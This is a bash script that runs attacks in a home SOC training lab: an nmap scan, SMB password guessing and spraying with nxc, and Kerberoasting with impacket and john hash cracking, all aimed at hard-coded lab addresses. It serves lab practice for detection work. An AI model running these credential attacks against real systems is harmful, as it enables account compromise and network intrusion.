#!/usr/bin/env bash
# Runs the home SOC lab attacks from Kali against the lab only (10.10.10.0/24).
# Usage: bash attacks/run-attacks.sh [1|2|3|4|all]
#   1 network scan, 2 password guessing, 3 password spraying, 4 Kerberoasting
# Attack 5 (post-exploitation) runs on WS01 itself: see attack-playbook.md.
set -u
DC=10.10.10.20
WS=10.10.10.30
DOMAIN=soclab.local
OUT="$HOME/soclab"
mkdir -p "$OUT" && cd "$OUT" || exit 1

step() { echo; echo "===== $1 | $(date -u '+%Y-%m-%d %H:%M:%S UTC') ====="; }

a1() {
  step "1. Network scan (T1046) -> DC01, WS01"
  nmap -sV -Pn -p 53,88,135,139,389,445,3389 "$DC" "$WS" -oN scan.txt
}

a2() {
  step "2. Password guessing (T1110.001) -> WS01, account j.perera"
  printf '%s\n' Password1 Welcome1 'Summer2026!' 'Winter2026!' Admin123 Qwerty123 \
    Password123 Letmein1 'Colombo2026!' Company123 Changeme1 > passwords.txt
  nxc smb "$WS" -u j.perera -p passwords.txt --timeout 15 | tee bruteforce.txt
}

a3() {
  step "3. Password spraying (T1110.003) -> DC01, password Spring2026!"
  printf '%s\n' administrator j.perera s.fernando a.kumar m.jayasinghe n.silva svc_sql backup it.admin > users.txt
  nxc smb "$DC" -u users.txt -p 'Spring2026!' --continue-on-success --timeout 15 | tee spray.txt
}

a4() {
  step "4. Kerberoasting (T1558.003) using n.silva"
  impacket-GetUserSPNs "$DOMAIN/n.silva:Spring2026!" -dc-ip "$DC" -request -outputfile kerberoast.hash | tee kerberoast.txt
  printf '%s\n' Password1 Welcome1 'SqlServer2026!' > svc-words.txt
  john --format=krb5tgs --wordlist=svc-words.txt kerberoast.hash
  john --show --format=krb5tgs kerberoast.hash | tee cracked.txt
}

case "${1:-all}" in
  1) a1 ;; 2) a2 ;; 3) a3 ;; 4) a4 ;;
  all) a1; a2; sleep 5; a3; sleep 5; a4 ;;
  *) echo "Usage: $0 [1|2|3|4|all]"; exit 1 ;;
esac
echo; echo "Outputs saved in $OUT"
